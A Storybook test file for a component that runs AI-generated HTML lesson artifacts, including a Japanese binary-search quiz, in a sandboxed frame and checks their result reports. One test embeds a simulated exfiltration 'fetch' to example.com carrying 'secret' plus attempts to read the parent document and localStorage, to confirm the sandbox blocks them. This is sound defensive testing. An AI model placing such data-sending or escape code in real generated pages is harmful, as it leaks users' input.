import type { Meta, StoryObj } from '@storybook/react-vite'
import { expect, fn, waitFor } from 'storybook/test'
import { checkHtmlArtifact } from '../check-html-artifact'
import { HtmlArtifactFrame } from './HtmlArtifactFrame'

const quiz = `<!DOCTYPE html>
<html lang="ja">
<head><meta charset="UTF-8"><title>二分探索</title>
<style>body{font-family:sans-serif;margin:16px}button{margin-right:8px}</style></head>
<body>
<h1>二分探索クイズ</h1>
<p>配列 [1, 3, 5, 7, 9] で 7 を探すとき、最初に比べる値は？</p>
<div id="choices"><button data-v="5">5</button><button data-v="1">1</button><button data-v="9">9</button></div>
<p id="feedback"></p>
<script>
document.querySelectorAll('#choices button').forEach((button) => button.addEventListener('click', () => {
  const ok = button.dataset.v === '5';
  document.getElementById('feedback').textContent = ok ? '正解！真ん中の 5 と比べます' : 'ちがいます';
  document.querySelectorAll('#choices button').forEach((b) => { b.disabled = true; });
  quri.report({ completed: true, score: ok ? 1 : 0, maxScore: 1 });
}));
</script>
</body>
</html>`

const meta = {
  title: 'Features/html-artifacts/HtmlArtifactFrame',
  component: HtmlArtifactFrame,
  args: { html: quiz, title: '二分探索', onReport: fn() },
  render: (args) => (
    <div className="h-[360px] w-[480px] border border-border">
      <HtmlArtifactFrame {...args} />
    </div>
  ),
} satisfies Meta<typeof HtmlArtifactFrame>

export default meta
type Story = StoryObj<typeof meta>

/** AI が作った小さなクイズを、アプリから切り離した枠で動かす */
export const クイズ: Story = {}

/** 教材が quri.report で知らせた結果は、形を確かめてから欄の持ち主に渡る */
export const 結果を知らせる教材: Story = {
  args: {
    html: '<p>読み終えました</p><script>quri.report({ completed: true, score: 3, maxScore: 3 })</script>',
  },
  play: async ({ args }) => {
    await waitFor(() =>
      expect(args.onReport).toHaveBeenCalledWith({ completed: true, score: 3, maxScore: 3 })
    )
  },
}

/** !manifest */
export const 外へ届かない検査: Story = {
  play: async () => {
    // sandbox と CSP は jsdom では効かないので、実際のブラウザで表示と同じ囲いの検査を確かめる
    const report = await checkHtmlArtifact(`<!DOCTYPE html><html><body>
<img src="https://example.com/x.png">
<button onclick="doesNotExist()">押す</button>
<script>
try { parent.document.title } catch (e) { setTimeout(() => { throw new Error('parent: ' + e.name) }) }
try { localStorage.length } catch (e) { setTimeout(() => { throw new Error('storage: ' + e.name) }) }
fetch('https://example.com/?typed=secret')
</script>
</body></html>`)

    await expect(report.blocked).toEqual([
      'img-src https://example.com/x.png',
      'connect-src https://example.com/?typed=secret',
    ])
    await expect(report.errors).toEqual(
      expect.arrayContaining([
        expect.stringContaining('doesNotExist is not defined (line 3)'),
        expect.stringContaining('parent: SecurityError'),
        expect.stringContaining('storage: SecurityError'),
        expect.stringContaining('Failed to fetch'),
      ])
    )
  },
}

/** 図の中の SVG のボタン（click を持たない要素）も押して、検査の結果を返す */
export const SVGのボタンも押す検査: Story = {
  play: async () => {
    const report = await checkHtmlArtifact(`<svg width="40" height="40">
<g role="button" onclick="quri.report({ completed: true })"><rect width="40" height="40"/></g>
</svg>`)

    await expect(report.errors).toEqual([])
    await expect(report.reported).toBe(true)
  },
}

/** 押す途中で思わぬ例外が起きても、検査は時間切れにならず、例外を結果に入れて返す */
export const 押す途中で止まっても返す検査: Story = {
  play: async () => {
    const report = await checkHtmlArtifact(`<button id="b">押す</button>
<script>document.getElementById('b').click = () => { throw new Error('押せない') }</script>`)

    await expect(report.errors).toEqual([expect.stringContaining('押せない')])
    await expect(report.textLength).toBe(2)
  },
}

/** 約束の形でない quri.report は、表示の側と同じく知らせたことにしない */
export const 約束の形でない結果の検査: Story = {
  play: async () => {
    const report = await checkHtmlArtifact(
      '<p>途中</p><script>quri.report({ score: 3 }); quri.report(undefined)</script>'
    )

    await expect(report.reported).toBe(false)
  },
}
